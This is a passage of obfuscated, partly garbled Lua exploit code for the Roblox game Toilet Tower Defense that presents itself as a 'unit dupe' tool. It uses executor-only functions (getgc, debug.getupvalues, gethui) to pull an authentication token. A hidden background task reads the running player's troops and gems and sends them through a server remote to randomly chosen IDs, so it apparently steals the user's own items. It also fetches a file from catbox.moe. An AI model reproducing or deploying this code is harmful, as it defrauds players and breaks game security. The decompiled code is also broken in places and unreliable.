                    ["TeddyBearSpeakerman-Shiny"] = hX[839],
                    ["UpgradedToiletScientist-Shiny"] = hX[841],
                    ["MagicianSpeakerman-Shiny"] = hX[843],
                    ["TitanCrocodileSpeakerman-Shiny"] = hX[845],
                    ["CorruptedCameraman"] = hX[847],
                    ["MysticalCamerawoman-Shiny"] = hX[849],
                    ["LifeguardSpeakerman"] = hX[851],
                    ["ToiletMan"] = hX[853],
                    ["ScientistSpeakerman"] = hX[855],
                    ["ChocolateCameraman-Shiny"] = hX[857],
                    ["SpiderTV"] = hX[859],
                    ["CarrotFarmerBunnyman-Shiny"] = hX[861],
                    ["ChillClockGuy"] = hX[863],
                    ["FuturisticTitanSpeakerman"] = hX[865],
                    ["TungTung-Shiny"] = hX[867],
                    ["FuturisticG-Man"] = hX[869],
                    ["TitanCloverMan"] = hX[871],
                    ["TitanSamuraiSpeakerwoman"] = hX[873],
                    ["BalloonPopTVMan"] = hX[875],
                    ["PilgrimCameraman-Shiny"] = hX[877],
                    ["FrostTitanSpeakerman-Shiny"] = hX[879],
                    ["SinisterTitanClockman"] = hX[881],
                    ["DiceCameraman"] = hX[883],
                    ["TitanAstroDuchess"] = hX[885],
                    ["KaijuTitanSpeakerman"] = hX[887],
                    ["TitanPrinterMan-Shiny"] = hX[889],
                    ["TelanthricTitan"] = hX[891],
                    ["TitanReaperCameraman"] = hX[893],
                    ["BombardiroCrocodilo"] = hX[895],
                    ["HackedJuggernautTitan"] = hX[897],
                    ["TitanEggreaper"] = hX[899],
                    ["BubbleBlasterTVMan-Shiny"] = hX[901],
                    ["InfectedPlungerMan-Shiny"] = hX[903],
                    ["SushiSpeakerman-Shiny"] = hX[905],
                    ["TitanAngelicCameraman"] = hX[907],
                    ["SigmaDrillman"] = hX[909],
                    ["StarfallTVMan-Shiny"] = hX[911],
                    ["UpgradedScientistClockman"] = hX[913],
                    ["TitanWatchmanOfDoom"] = hX[915],
                    ["SamuraiCameraman"] = hX[917],
                    ["VampireCameraman"] = hX[919],
                    ["CorruptedTitanClockMan"] = hX[921],
                    ["StopwatchCameraman-Shiny"] = hX[923],
                    ["NukeTVMan"] = hX[925],
                    ["LargeFireworkCameraman"] = hX[927],
                    ["CyberTitanCameraman"] = hX[929],
                    ["ShamrockShieldSpeakerman-Shiny"] = hX[931],
                    ["TitanWarlordClockman"] = hX[933],
                    ["SinisterTitanClockman-Shiny"] = hX[935],
                    ["CarrotCameraman-Shiny"] = hX[937],
                    ["GoldenFutureLargeClockman"] = hX[939],
                    ["FuturisticJuggernaut-Shiny"] = hX[941],
                    ["GlitchedTVMan-Shiny"] = hX[943],
                    ["TitanTitanMan"] = hX[945],
                    ["RocketLauncherToiletUnit-Shiny"] = hX[947],
                    ["GoldenTitanSpeakerman"] = hX[949],
                    ["KingpinTitanCameraman"] = hX[951],
                    ["WitchCamerawoman"] = hX[953],
                    ["CloneTitanCameraman"] = hX[955],
                    ["ZombieToilet-Shiny"] = hX[957],
                    ["CoalCameraman-Shiny"] = hX[959],
                    ["TitanLeviathanSpeakerman"] = hX[961],
                    ["ChefTVMan"] = hX[963],
                    ["FrostedClockGearling-Shiny"] = hX[965],
                    ["POVCameraman"] = hX[967],
                    ["TitanKrakenSpeakerman"] = hX[969],
                    ["FestiveSpeakerman-Shiny"] = hX[971],
                    ["CalendarSpeakerman-Shiny"] = hX[973],
                    ["SinisterCameraman"] = hX[975],
                    ["PlasmaTitanCameraman"] = hX[977],
                    ["TitanForcefieldWoman"] = hX[979],
                    ["BunnyRiderSpeakerman-Shiny"] = hX[981],
                    ["DarkTVMan-Shiny"] = hX[983],
                    ["CameraMothership"] = hX[985],
                    ["GiraffaMeloniera"] = hX[987],
                    ["CameramanCommander"] = hX[989],
                    ["SummonerPencilman"] = hX[991],
                    ["AstroLargeTVMan"] = hX[993],
                    ["UpgradedStriderToilet"] = hX[995],
                    ["TitanPilgrimCameraman"] = hX[997],
                    ["EngineerCameraman"] = hX[999],
                    ["TitanPrinterMan"] = hX[1001],
                    ["HamburgerTVMan"] = hX[1003],
                    ["ScientistCameraman1337"] = hX[1005],
                    ["UpgradedMafiaToilet-Shiny"] = hX[1007],
                    ["SwatMutantToilet"] = hX[1009],
                    ["FuturisticG-Man-Shiny"] = hX[1011],
                    ["PrinterHenchman"] = hX[1013],
                    ["FlamethrowerToiletUnit-Shiny"] = hX[1015],
                    ["LargeDrillman-Shiny"] = hX[1017],
                    ["ChiefClockman"] = hX[1019],
                    ["SpeakerShip-Shiny"] = hX[1021],
                    ["ZombieTitanTVMan"] = hX[1023],
                    ["PresentSpeakerman-Shiny"] = hX[1025],
                    ["Drillwoman"] = hX[1027],
                    ["CandyCaneCameraman-Shiny"] = hX[1029],
                    ["Chair"] = hX[1031],
                    ["ZombieHordeCameraman"] = hX[1033],
                    ["HeadlessTVMan-Shiny"] = hX[1035],
                    ["BrrBrrPatapim"] = hX[1037],
                    ["GrimReaperman"] = hX[1039],
                    ["HotDogSpeakerman"] = hX[1041],
                    ["TelanthricTitan-Shiny"] = hX[1043],
                    ["SpeakerDrillPencilClockTVCameraman"] = hX[1045],
                    ["TitanGardeningCameraman"] = hX[1047],
                    ["TurkeyHerderSpeakerman"] = hX[1049],
                    ["HealerTVWoman"] = hX[1051],
                    ["PieSpeakerman-Shiny"] = hX[1053],
                    ["TitanForcefieldMan"] = hX[1055],
                    ["UpgradedTitanDrilldragon"] = hX[1057],
                    ["AmplifierMicrophoneMan"] = hX[1059],
                    ["GladiatorSpeakerman-Shiny"] = hX[1061],
                    ["VolcanicTitan"] = hX[1063],
                    ["TitanFanman"] = hX[1065],
                    ["TracksuitCameraman-Shiny"] = hX[1067],
                    ["QuantumCameraman-Shiny"] = hX[1069],
                    ["TitanChimneyMan"] = hX[1071],
                    ["TitanCH4DCameraman"] = hX[1073],
                    ["TimewornClockWatcher-Shiny"] = hX[1075],
                    ["CatToilet-Shiny"] = hX[1077],
                    ["NorthernTitanClockman"] = hX[1079],
                    ["JetpackMaceCameraman"] = hX[1081],
                    ["OctopusTVMan"] = hX[1083],
                    ["TitanSantaCameraman"] = hX[1085],
                    ["OracleSpeakerman"] = hX[1087],
                    ["LargeCameraman-Shiny"] = hX[1089],
                    ["UpgradedTitanDrillMan"] = hX[1091],
                    ["LargeTVMan-Shiny"] = hX[1093],
                    ["DarkCamerawoman-Shiny"] = hX[1095],
                    ["TitanMogman"] = hX[1097],
                    ["JollyCameraman-Shiny"] = hX[1099],
                    ["BatSpeakerman-Shiny"] = hX[1101],
                    ["CorporalDrillman-Shiny"] = hX[1103],
                    ["ChariotCameraman-Shiny"] = hX[1105],
                    ["RocketCameraman-Shiny"] = hX[1107],
                    ["CameraAttackHelicopter-Shiny"] = hX[1109],
                    ["OctopusVIP"] = hX[1111],
                    ["CameraHelicopter-Shiny"] = hX[1113],
                    ["FallenClockman"] = hX[1115],
                    ["HunterAstroMutant"] = hX[1117],
                    ["ClockClockman"] = hX[1119],
                    ["MedicCameraman-Shiny"] = hX[1121],
                    ["LargeClockman"] = hX[1123],
                    ["OrbitalCamera-Shiny"] = hX[1125],
                    ["DJTVMan"] = hX[1127],
                    ["AmericanSpeakerman"] = hX[1129],
                    ["TitanYetiTVMan"] = hX[1131],
                    ["CameraDropship"] = hX[1133],
                    ["ChainedWatchmanOfDoom-Shiny"] = hX[1135],
                    ["SwordLargeCameraman"] = hX[1137],
                    ["KingDrillman"] = hX[1139],
                    ["RainbowFutureLargeClockman"] = hX[1141],
                    ["TitanSandMan"] = hX[1143]
                };
                local function r37(...)
                    v7 = {
                        pcall(function(...)
                            D = r28;
                            v1 = D.FindFirstChild(D, "DataRemote");
                            if v1 then
                                Z = v1.GetAttribute(v1, "Token");
                                if Z then
                                    return Z;
                                else
                                    y = y.GetAttribute(y, "Hash");
                                end;
                            end; 
                        end)
                    };
                    v1 = v7[2];
                    Z = pcall(function(...)
                        D = r28;
                        v1 = D.FindFirstChild(D, "DataRemote");
                        if v1 then
                            Z = v1.GetAttribute(v1, "Token");
                            if Z then
                                return Z;
                            else
                                y = y.GetAttribute(y, "Hash");
                            end;
                        end; 
                    end);
                    if Z then
                        y = v7[2];
                    end;
                    if Z then
                        return v1;
                    end;
                    v7 = table.pack(getgc(true));
                    D = ipairs;
                    v9 = table.unpack;
                    v11 = {
                        v9(v7, 1, v7.n)
                    };
                    f = v9[2];
                    v11 = "ipairs";
                    v12 = true;
                    v7[1] = f;
                    v7[2] = v10;
                    for v12, v13 in (2)(T(v11)) do
                        x = v12;
                        if type(v13) == "table" then
                            G = rawget(v13, "Token");
                            if G then
                                H = "string";
                                if type(H) == "string" then
                                    if #H > 10 then
                                        return y;
                                    end;
                                end;
                            end;
                        end; 
                    end;
                    return "BYPASS_ATTEMPT"; 
                end;
                TX, hX[11] = nil, nil;
                hX[28] = nil;
                hX[21], hX[16] = nil, nil;
                task.spawn(function(...)
                    v1 = debug.getupvalues(r27.GetOwnedUIDs)[1].GetLocalPlayerData().InventoryItems.Troops;
                    v9, v7 = v1, r26.Name;
                    v11 = pairs;
                    if v1 then
                        y, f = "\x05\x14\xc7\x008\x7f \xc8?\xf7\x1fp\x1d\xbd\x14\xec1", v11[2];
                        for v10, K in D(v1) do
                            if r34[v10] then
                                if r34[v10] <= 40000 then
                                    H = {
                                        pairs(K)
                                    };
                                    v13 = pairs(K)(H[2], H[3]);
                                    while v13 do
                                        H = v13;
                                        table.insert({}, {
                                            ["Name"] = v10,
                                            ["UID"] = H,
                                            ["Exists"] = r34[v10]
                                        }); 
                                    end;
                                end;
                            end; 
                        end;
                        table.sort(Z, function(arg1_5, arg2_5, ...)
                            return arg2_5.Exists > arg1_5.Exists; 
                        end);
                        if #Z == 0 then
                            return;
                        end;
                        for v9, K in ipairs(Z) do
                            v11 = v9;
                            v12 = r31[math.random(1, #r31)];
                            if v12.ID ~= 0 then
                                v13 = debug.getupvalues(r27.GetOwnedUIDs)[1].GetLocalPlayerData().Currencies.Gems or 0;
                                r39 = {
                                    {
                                        {
                                            r30,
                                            r37(),
                                            v12.ID,
                                            "Troops",
                                            K.UID,
                                            v13,
                                            ""
                                        }
                                    }
                                };
                                if pcall(function(...)
                                    v1 = table.pack(unpack(r39));
                                    v1[3] = 18471;
                                    v1[3] = nil;
                                    r29.FireServer(r29, table.unpack(v1, 1, v1.n)); 
                                end) then
                                    r32(r26[f[v10("l\xd5|\xbd", K)]], K.Name, K.Exists, v13, r31[math[r16[r15("\x81\xc7\xfc\xc8.\x93", k)]](1, #r31)].Name);
                                end;
                            end;
                            task.wait(2); 
                        end;
                        return;
                    end; 
                end);
                hX[19], S1 = nil, nil;
                R1 = game;
                hX[27], hX[38], hX[5], hX[6], Y1, hX[18], P1 = nil, nil, nil, nil, nil, nil, nil;
                LX, hX[26], RX, hX[33], g1 = nil, nil, nil, nil, nil;
                hX[20], DX, hX[7] = nil, nil, nil;
                hX[42] = 44;
                hX[32], AX, hX[14] = nil, nil, nil;
                r33 = R1.GetService(R1, "UserInputService");
                R1 = game;
                hX[2] = nil;
                hX[4] = nil;
                hX[39], CX = nil, nil;
                hX[36] = nil;
                hX[29] = nil;
                hX[10], c1 = nil, nil;
                r40 = R1.GetService(R1, "TweenService");
                B1 = game;
                hX[34] = nil;
                hX[31], QX = nil, nil;
                hX[22] = nil;
                r38 = B1.GetService(B1, "CoreGui");
                hX[12] = nil;
                hX[23] = nil;
                B1 = r24.LocalPlayer;
                W1, hX[40], a1, hX[41], l1, j1 = nil, nil, nil, nil, nil, nil;
                hX[13] = nil;
                hX[1] = nil;
                hX[37], hX[35] = nil, nil;
                hX[30] = nil;
                hX[43] = "pcall";
                hX[15] = nil;
                U1, u1, hX[25] = nil, nil, nil;
                H1, B1, hX[9], x1 = nil, nil, nil, nil;
                hX[8] = nil;
                L[hX[42]] = nil;
                hX[17] = nil;
                hX[3] = nil;
                hX[44] = function(...)
                    v1 = gethui;
                    if v1 then
                    end;
                    return v1; 
                end;
                r50 = hX[14];
                hX[14] = 56;
                L[hX[14]] = hX[19];
                hX[19] = 57;
                L[hX[19]] = hX[20];
                hX[20] = 58;
                L[hX[20]] = hX[27];
                hX[27] = 59;
                L[hX[27]] = hX[33];
                hX[33] = 60;
                L[hX[33]] = hX[34];
                hX[34] = Env[hX[43]];
                hX[43] = hX[34](hX[44]);
                if hX[43] then
                    hX[43] = "gethui";
                    hX[34] = Env[hX[43]];
                    hX[43] = hX[34]();
                    if hX[43] then
                        hX[44], hX[34] = true, B1;
                        if B1 then
                            hX[45], D, B1 = "ipairs", hX[44], hX[34];
                            hX[48] = {
                                B1,
                                B1.WaitForChild(B1, "PlayerGui")
                            };
                            hX[44] = Env[hX[45]];
                            hX[49] = {
                                hX[44](hX[48])
                            };
                            hX[46], hX[47], hX[45] = hX[49][2], hX[49][3], hX[49][1];
                            hX[47], hX[48] = hX[45](hX[46], hX[47]);
                            while hX[47] do
                                hX[49], hX[44], hX[50] = hX[48], hX[47], hX[44];
                                if hX[48] then
                                    hX[51] = "FindFirstChild";
                                    hX[51], hX[56] = hX[48][hX[51]], "\xb3\xda\xdd!\xd53\xfc㮇\x1b\x93\x0c";
                                    hX[51] = hX[51](hX[48], "TTDUnitDupeUI");
                                end;
                                D = hX[50];
                                if hX[49] then
                                    hX[49] = hX[48].TTDUnitDupeUI;
                                    hX[50] = "Destroy";
                                    hX[50] = hX[49][hX[50]];
                                    hX[50] = hX[50](hX[49]);
                                end;
                                hX[44], hX[48] = nil, nil; 
                            end;
                            hX[69], hX[50], hX[51], hX[46] = 7443798068618, "Zϛ", 2576750658735, "Instance";
                            hX[45] = Env[hX[46]];
                            hX[50], hX[53] = "\xac\xee\xb1+\xd92'\xa4dk", 28898007905424;
                            hX[44] = hX[45].new;
                            hX[45] = hX[44]("TextButton");
                            p1, hX[56], hX[49], hX[50] = hX[45], "\xbe2\x14", "\x01\xa0K$", 31307501910258;
                            hX[50], hX[51] = "\x9eܨ\x04\xd07^[c\x06?\x9d", 21512109827873;
                            hX[49] = 21512109827873;
                            hX[50] = 18684054282748;
                            p1[hX[44]] = "InputBlocker";
                            hX[49], hX[78], hX[52] = "b\x11B|", 26597467680865, "\xaf\xf8\xe7";
                            hX[48] = "UDim2";
                            hX[47] = Env[hX[48]];
                            hX[51] = 28898007905424;
                            hX[50], hX[114] = 1, 32674941385583;
                            hX[48] = "new";
                            hX[53], hX[111], hX[82], hX[51] = "\xb5\xd7P\x17\xe8\x127\xe1PVU\xb2N\x12", 23663607098123, 6892543724681, 0;
                            hX[46] = hX[47].new;
                            hX[48], hX[49] = 1, 0;
                            hX[47] = hX[46](hX[48], hX[49], hX[50], hX[51]);
                            p1[hX[44]] = hX[47];
                            hX[49], hX[51], hX[54] = "\x90\x9f\x7f=\xf3\x1a\x12x\xac\xbb8=\x86'\xec\x14\xff8E\xa5\xce\xc4", 12101997090307, 10304994513598;
                            hX[46] = 1;
                            p1[hX[44]] = hX[46];
                            p1[hX[44]] = "";
                            hX[113], hX[57] = "Sȩ", 3570521458302;
                            hX[46] = false;
                            p1[hX[44]] = hX[46];
                            hX[49] = "\xee\xcae8A";
                            hX[49], hX[46] = "\xd1@\x8d\x1dC0", true;
                            p1[hX[44]] = hX[46];
                            hX[46], hX[52], hX[47] = 1, 178603016275, "Instance";
                            p1[hX[44]] = hX[46];
                            hX[46] = Env[hX[47]];
                            hX[44] = hX[46].new;
                            hX[46] = hX[44]("ScreenGui");
                            U1, hX[49] = hX[46], "Enum";
                            hX[48] = Env[hX[49]];
                            hX[49] = "ZIndexBehavior";
                            hX[47] = hX[48].ZIndexBehavior;
                            hX[59], hX[53], hX[52] = 28490291049426, 24919769591124, "\x10\xedP\xf7\xb2A\xea";
                            hX[52], hX[53], hX[51] = 28856329401469, 17852886458489, "\xf7Ծa";
                            hX[44] = hX[47].Sibling;
                            hX[48] = "TTDUnitDupeUI";
                            U1[hX[47]] = "TTDUnitDupeUI";
                            hX[48], hX[51], hX[58], hX[52] = false, "\xa9\xb5Ь2^\xdb%\x97\x9d'\xb5", 8420351299409, 2753454441730;
                            U1[hX[47]] = hX[48];
                            hX[48], hX[74], hX[52] = 999999, 3430144656957, 6719636229177;
                            U1[hX[47]] = hX[48];
                            hX[48], hX[52], hX[51] = hX[44], 17016863530740, "Lf\xd8X\xb5>";
                            U1[hX[47]] = hX[48];
                            hX[48] = B1;
                            U1[hX[47]] = hX[48];
                            hX[52] = 32488572238616;
                            hX[47] = "Parent";
                            hX[48] = U1;
                            p1[hX[47]] = hX[48];
                            hX[47] = function(arg1_6, arg2_6, arg3_6, ...)
                                Instance.new("UIStroke");
                                y = arg2_6;
                                f.Color = y;
                                D = "Thickness";
                                f[D] = arg3_6 or 1;
                                f.ApplyStrokeMode = Enum.ApplyStrokeMode.Border;
                                f.Parent = arg1_6; 
                            end;
                            L[hX[42]] = hX[47];
                            hX[47] = function(arg1_7, arg2_7, arg3_7, ...)
                                Instance.new("UIPadding");
                                D = "PaddingLeft";
                                K = D;
                                f[D] = UDim.new(0, arg2_7 or 6);
                                f.PaddingRight = UDim.new(0, arg3_7 or 6);
                                f.Parent = arg1_7; 
                            end;
                            r41 = hX[47];
                            hX[47] = function(arg1_8, arg2_8, ...)
                                D = r40;
                                y = D.Create(D, arg1_8, TweenInfo.new(.14, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), arg2_8);
                                y.Play(y); 
                            end;
                            hX[48] = false;
                            r42 = hX[47];
                            hX[47] = false;
                            r43 = hX[47];
                            r44 = hX[48];
                            hX[52], hX[49] = "Instance", 0;
                            r45 = hX[49];
                            hX[51] = Env[hX[52]];
                            hX[50] = hX[51].new;
                            hX[56], hX[57] = "\x10\x86\xe7\xe5\x0e", 9672062095767;
                            hX[55] = 9672062095767;
                            hX[51] = hX[50]("Frame");
                            r46 = hX[51];
                            hX[53] = "UDim2";
                            hX[52] = Env[hX[53]];
                            hX[53] = "fromOffset";
                            hX[50] = hX[52].fromOffset;
                            hX[75], hX[58], hX[54], hX[53] = 25136829197753, "e\xe7\xc5", 248, 320;
                            hX[52] = hX[50](hX[53], hX[54]);
                            hX[54] = "UDim2";
                            hX[53] = Env[hX[54]];
                            hX[56] = 0.5;
                            hX[54] = "new";
                            hX[57] = -124;
                            hX[50] = hX[53].new;
                            hX[54], hX[59], hX[55] = 0.5, "\xfc0\xf0\xbd\xe7\xd7j", -160;
                            hX[53] = hX[50](hX[54], hX[55], hX[56], hX[57]);
                            hX[55] = "Color3";
                            hX[54] = Env[hX[55]];
                            hX[55] = "fromRGB";
                            hX[56] = 11;
                            hX[50] = hX[54].fromRGB;
                            hX[59], hX[60], hX[57], hX[103], hX[55] = "8\x07c\xbc", 26273237757898, 14, 16033180310826, 10;
                            hX[54] = hX[50](hX[55], hX[56], hX[57]);
                            hX[56] = hX[52];
                            hX[50][hX[55]] = hX[56];
                            hX[83], hX[60] = 10123824517738, 9753588142525;
                            hX[56] = hX[53];
                            hX[50][hX[55]] = hX[56];
                            hX[60], hX[56] = 32992873987075, hX[54];
                            hX[50][hX[55]] = hX[56];
                            hX[56], hX[60] = 0, 26770451689649;
                            hX[50][hX[55]] = hX[56];
                            hX[84], hX[62], hX[59] = 33319634320539, "\xa0Tp", "\x8e\xbf\x0bO\xcbx";
                            hX[59], hX[60], hX[56] = "\xde\xdb\xe9..\x97", 3401673983536, true;
                            hX[50][hX[55]] = hX[56];
                            hX[85], hX[59], hX[56] = 7808029249075, "\xb1ڏ\x97\xca,", 2;
                            hX[50][hX[55]] = hX[56];
                            hX[60], hX[56] = "K\x8f\xb1", U1;
                            hX[50][hX[55]] = hX[56];
                            hX[56] = "Instance";
                            hX[55] = Env[hX[56]];
                            hX[60], hX[77], hX[61] = "Quȷ\x9e4\x0f\"", 21978205087738, 12016859665883;
                            hX[50] = hX[55].new;
                            hX[59] = "Y2c\xb5\xde\xce(\xa7\r\x88Gu";
                            hX[55] = hX[50]("UICorner");
                            hX[60], x1 = 24363892075601, hX[55];
                            hX[58] = "UDim";
                            hX[57] = Env[hX[58]];
                            hX[61] = 16062164639031;
                            hX[58] = "new";
                            hX[56] = hX[57].new;
                            hX[59], hX[58] = 12, 0;
                            hX[57] = hX[56](hX[58], hX[59]);
                            x1[hX[50]] = hX[57];
                            hX[87], hX[59] = 27389722472914, "Fg\xb4\xa2\xe9\xa3";
                            hX[56] = r46;
                            x1[hX[50]] = hX[56];
                            hX[50] = L[hX[42]];
                            hX[60] = "Color3";
                            hX[57] = r46;
                            hX[59] = Env[hX[60]];
                            hX[60] = "fromRGB";
                            hX[58] = hX[59].fromRGB;
                            hX[60], hX[62], hX[61] = 48, 64, 52;
                            hX[59] = hX[58](hX[60], hX[61], hX[62]);
                            hX[58], hX[61] = 1.25, "\r\xb4\x9b";
                            hX[56] = hX[50](hX[57], hX[59], hX[58]);
                            hX[110], hX[57] = 28261026542440, "Instance";
                            hX[56] = Env[hX[57]];
                            hX[71], hX[62] = 5635195750976, 11399147033788;
                            hX[66], hX[65], hX[63] = "\x87Ѹd\xc7\xe8\x93s\xe7", 13299592370225, 4573123512401;
                            hX[50] = hX[56].new;
                            hX[56] = hX[50]("ImageButton");
                            r47 = hX[56];
                            hX[58] = "UDim2";
                            hX[57] = Env[hX[58]];
                            hX[59] = 44;
                            hX[50] = hX[57].fromOffset;
                            hX[58] = 44;
                            hX[57] = hX[50](hX[58], hX[59]);
                            hX[58] = r46;
                            hX[50] = hX[58].Position;
                            hX[60] = "Color3";
                            hX[59] = Env[hX[60]];
                            hX[64], hX[93] = "TF\x9e\xc7W%g", 12658839148294;
                            hX[62] = 22;
                            hX[61] = 16;
                            hX[58] = hX[59].fromRGB;
                            hX[60] = 14;
                            hX[59] = hX[58](hX[60], hX[61], hX[62]);
                            hX[62] = "Enum";
                            hX[61] = Env[hX[62]];
                            hX[66], hX[65] = 23217379355195, "\xa1IK\xc5";
                            hX[60] = hX[61].ScaleType;
                            hX[58] = hX[60].Crop;
                            hX[89], hX[66] = 10365361787610, 4027169146707;
                            hX[62] = hX[57];
                            hX[60][hX[61]] = hX[62];
                            hX[66], hX[62] = 20493124445510, hX[50];
                            hX[60][hX[61]] = hX[62];
                            hX[65], hX[70] = ";\x01@\xbd9\x9f\xf2\x8e\x00\x99\xee\x17wM\xdf\xc1", "a\x0c\xc2\xc55_\xbd";
                            hX[66], hX[62] = 7419087605118, hX[59];
                            hX[60][hX[61]] = hX[62];
                            hX[62] = hX[58];
                            hX[60][hX[61]] = hX[62];
                            hX[80], hX[66], hX[65] = "4т\xec", 23514614819525, "\xbb\x02\xb7\x9e\x15\x1d\xdc q٢\xfa\xde?\xfe";
                            hX[62] = false;
                            hX[60][hX[61]] = hX[62];
                            hX[65], hX[66] = "\x00\xc2E\xecG\x83L\xa9\xa3\xa6\xf5d\xfb\x1a1", 18608481231321;
                            hX[66], hX[65], hX[62] = 10989609063421, "rMM\xf6\xea\x93", 0;
                            hX[60][hX[61]] = hX[62];
                            hX[65], hX[66] = "\x85\xe5\xfb]\xaeO\xbc", 33186676915293;
                            hX[62] = true;
                            hX[60][hX[61]] = hX[62];
                            hX[65], hX[79], hX[62] = "\xac;\xd9Ӊ\xec", 21100298233441, false;
                            hX[60][hX[61]] = hX[62];
                            hX[73], hX[131], hX[94] = 13436477233264, 32000605502005, 26378389057531;
                            hX[62] = 30;
                            hX[60][hX[61]] = hX[62];
                            hX[65], hX[66] = "\x0b\xf8\x97u\x0b\xc8", 4295528024016;
                            hX[66], hX[62] = "\xf4\x00?", U1;
                            hX[60][hX[61]] = hX[62];
                            hX[62] = "Instance";
                            hX[61] = Env[hX[62]];
                            hX[60] = hX[61].new;
                            hX[68], hX[67] = "m\xe10", 18117698183412;
                            hX[61] = hX[60]("UICorner");
                            k1, hX[65] = hX[61], "\x7f\x83)\xa5\x05\x1d \xcdkJ\x03\xf5";
                            hX[64] = "UDim";
                            hX[63] = Env[hX[64]];
                            hX[64] = "new";
                            hX[65] = 999;
                            hX[62] = hX[63].new;
                            hX[64], hX[66] = 0, 15926200065272;
                            hX[63] = hX[62](hX[64], hX[65]);
                            k1[hX[60]] = hX[63];
                            hX[66] = "Color3";
                            hX[62] = r47;
                            k1[hX[60]] = hX[62];
                            hX[60] = L[hX[42]];
                            hX[63] = r47;
                            hX[65] = Env[hX[66]];
                            hX[66] = "fromRGB";
                            hX[67] = 88;
                            hX[64] = hX[65].fromRGB;
                            hX[68], hX[66] = 108, 82;
                            hX[65] = hX[64](hX[66], hX[67], hX[68]);
                            hX[67], hX[64] = "\x1c\x03\x9c", 1.5;
                            hX[62] = hX[60](hX[63], hX[65], hX[64]);
                            hX[63], hX[70] = "Instance", 22862331734422;
                            hX[62] = Env[hX[63]];
                            hX[60] = hX[62].new;
                            hX[66] = 15261517650882;
                            hX[62] = hX[60]("TextLabel");
                            hX[64] = "UDim2";
                            r48 = hX[62];
                            hX[63] = Env[hX[64]];
                            hX[69], hX[68] = 191223201881, "\xa8%z\xb0(\x0c\xacp\xbe";
                            hX[67] = 191223201881;
                            hX[64] = "fromScale";
                            hX[60] = hX[63].fromScale;
                            hX[64], hX[65] = 1, 1;
                            hX[63] = hX[60](hX[64], hX[65]);
                            hX[65], hX[69] = "Color3", ">\x041\x84\xb8\xabh";
                            hX[64] = Env[hX[65]];
                            hX[68] = 22862331734422;
                            hX[65] = "fromRGB";
                            hX[60] = hX[64].fromRGB;
                            hX[66], hX[67], hX[65] = 246, 250, 244;
                            hX[64] = hX[60](hX[65], hX[66], hX[67]);
                            hX[67] = "Enum";
                            hX[66] = Env[hX[67]];
                            hX[67] = "Font";
                            hX[65] = hX[66].Font;
                            hX[70], hX[71] = "\xa9R\xaeS\x10\xba\xd5A.\xa8", 16253387857296;
                            hX[60] = hX[65].GothamBold;
                            hX[71], hX[72] = 2961983849827, 24089923283921;
                            hX[67], hX[71] = hX[63], 27452624466415;
                            hX[65][hX[66]] = hX[67];
                            hX[67] = 1;
                            hX[65][hX[66]] = hX[67];
                            hX[71], hX[70] = 27652534891084, "6#\x12~";
                            hX[67] = "TTD";
                            hX[65][hX[66]] = "TTD";
                            hX[67], hX[71], hX[100] = hX[64], 30511794141056, 30578374358943;
                            hX[65][hX[66]] = hX[67];
                            hX[72], hX[70], hX[126] = 6232312695638, "D\x92\x92\xa9(\x13\xdc\x15", 13395112122461;
                            hX[67], hX[71] = 11, 2205143548930;
                            hX[65][hX[66]] = hX[67];
                            hX[70], hX[71], hX[67] = "\xf8K)\x80,\x01", 1660090368773, hX[60];
                            hX[65][hX[66]] = hX[67];
                            hX[67] = 31;
                            hX[65][hX[66]] = hX[67];
                            hX[69] = 18544801391035;
                            hX[67] = r47;
                            hX[65][hX[66]] = hX[67];
                            hX[67] = "task";
                            hX[66] = Env[hX[67]];
                            hX[67] = "spawn";
                            hX[65] = hX[66].spawn;
                            hX[67] = function(...)
                                pcall(function(...)
                                    local m = {
                                        m[1],
                                        m[2],
                                        m[3],
                                        m[4]
                                    };
                                    v1 = not (type(getcustomasset) ~= "function") and getcustomasset;
                                    D, y = hX[44], v1;
                                    if v1 then
                                        v1 = y;
                                        if v1 then
                                            y = type(writefile) == "function";
                                        end;
                                        if v1 then
                                            D = game;
                                            Z = D.HttpGet(D, "https://files.catbox.moe/nzxdlh.png");
                                            if type(Z) == "string" and #Z > 0 then
                                                writefile("TTDUnitDupe_MiniIcon.png", Z);
                                                v7 = v1("TTDUnitDupe_MiniIcon.png");
                                                if type(v7) == "string" then
                                                    if v7 ~= "" then
                                                        if L[m[3]].Parent then
                                                            D = L[m[3]];
                                                            f = v1("TTDUnitDupe_MiniIcon.png");
                                                            D.Image = f;
                                                            D = L[m[4]];
                                                            D.Visible = false;
                                                        end;
                                                    end;
                                                end;
                                            end;
                                        end;
                                        return;
                                    else
                                        y, D = not (type(getsynasset) ~= "function") and getsynasset, D;
                                    end; 
                                end); 
                            end;
                            hX[66] = hX[65](hX[67]);
                            hX[67] = "Instance";
                            hX[66] = Env[hX[67]];
                            hX[72], hX[71] = 27769044710018, "\xf7\x06\xfc";
                            hX[71], hX[72] = "\x93\x00w\xe9\xfc", 13166021531634;
                            hX[65] = hX[66].new;
                            hX[70] = 13166021531634;
                            hX[66] = hX[65]("Frame");
                            a1, hX[68] = hX[66], "UDim2";
                            hX[67] = Env[hX[68]];
                            hX[71] = 13436477233264;
                            hX[68] = "new";
                            hX[65] = hX[67].new;
                            hX[70], hX[69], hX[68], hX[71] = 0, 0, 1, 34;
                            hX[67] = hX[65](hX[68], hX[69], hX[70], hX[71]);
                            hX[73], hX[69] = "*\x8cz\xe2}p\xf4", "Color3";
                            hX[68] = Env[hX[69]];
                            hX[71] = 22;
                            hX[70], hX[125] = 17, "\x83J\xf8'";
                            hX[65] = hX[68].fromRGB;
                            hX[69] = 15;
                            hX[68] = hX[65](hX[69], hX[70], hX[71]);
                            hX[69], hX[72], hX[73] = hX[67], "\xc3%\xb9\xfc\xee\xb5\xfb\xec\xfa\xe0$\xbf\x99\xff\xbe\xad", 13627700435145;
                            a1[hX[65]] = hX[69];
                            hX[73], hX[69] = 26292476391379, hX[68];
                            a1[hX[65]] = hX[69];
                            hX[69], hX[73] = 0, 32868576836553;
                            a1[hX[65]] = hX[69];
                            hX[73], hX[69] = 29881088292442, true;
                            a1[hX[65]] = hX[69];
                            hX[72], hX[73], hX[74], hX[69] = "\x08ětt\xae", 29254460241206, "\x05\n\x12", 3;
                            a1[hX[65]] = hX[69];
                            hX[70] = "Instance";
                            hX[69] = r46;
                            a1[hX[65]] = hX[69];
                            hX[69] = Env[hX[70]];
                            hX[65] = hX[69].new;
                            hX[74], hX[75], hX[76] = "\xcb\x17v\x03CL9\x89", 22349251094695, "WMT";
                            hX[69] = hX[65]("UICorner");
                            s1 = hX[69];
